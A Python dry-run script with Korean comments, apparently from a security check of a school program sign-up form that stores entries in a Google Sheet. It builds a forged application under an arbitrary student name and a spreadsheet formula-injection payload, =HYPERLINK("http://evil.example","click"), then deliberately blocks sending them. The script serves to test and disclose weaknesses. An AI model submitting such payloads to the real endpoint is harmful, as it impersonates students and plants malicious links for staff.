"""
4_spoof_dryrun.py
위조/사전 신청이 "가능한지"만 보여주는 드라이런.
★실제 전송 안 함★ - 시트 오염 방지 위해 POST 코드 자체를 막아둠.
검증 항목: 클라가 보내는 payload 구조 = 시트 컬럼 구조 유추 + 위조 가능성.
실행: python3 4_spoof_dryrun.py
"""
import json
from common import fetch, extract_client_data, TARGET

_, _, html = fetch(TARGET)
url = extract_client_data(html)["script_url"]

# 소스의 postToSheets(...) 가 보내는 필드 그대로
forged_payload = {
    "cls": "1",
    "num": "99",                 # 임의 번호
    "name": "테스트위조",          # 임의 이름 (서버가 학번↔이름 대조 안 하면 통과)
    "programId": 1,
    "programName": "스포츠로 진로 화수분 만들기",
}

# 수식 인젝션 예시 payload (선생님이 시트 열면 실행될 수 있는 형태)
formula_inject = dict(forged_payload, name='=HYPERLINK("http://evil.example","click")')

print("=" * 60)
print("[시트 컬럼 = POST payload 필드 유추]")
print("=" * 60)
print("엔드포인트:", url)
print("→ 시트 추정 컬럼: [타임스탬프(서버), 반, 번호, 이름, 프로그램ID, 프로그램명]")
print()
print("위조 신청 payload (전송하면 남 명의로 기록될 형태):")
print(json.dumps(forged_payload, ensure_ascii=False, indent=2))
print()
print("수식 인젝션 payload (name 필드에 수식):")
print(json.dumps(formula_inject, ensure_ascii=False, indent=2))

# ----- 안전장치: 실제 전송 차단 -----
SEND = False  # 절대 True 로 바꾸지 말 것. True 여도 아래에서 막음.
if SEND:
    raise SystemExit("거부: 이 스크립트는 비파괴 전용. 실제 신청 전송은 시트를 오염시킴.")

print()
print("=" * 60)
print("※ 실제 POST는 전송하지 않음(SEND=False, 하드 차단).")
print("  서버검증(토큰/학번↔이름/시각/정원/수식이스케이프)이 없으면")
print("  위 payload들이 그대로 시트에 기록됨 = 위조/인젝션 가능.")
print("  검증하려면 본인 시트 + 본인만 보는 테스트 환경에서만 직접 시도할 것.")
print("=" * 60)
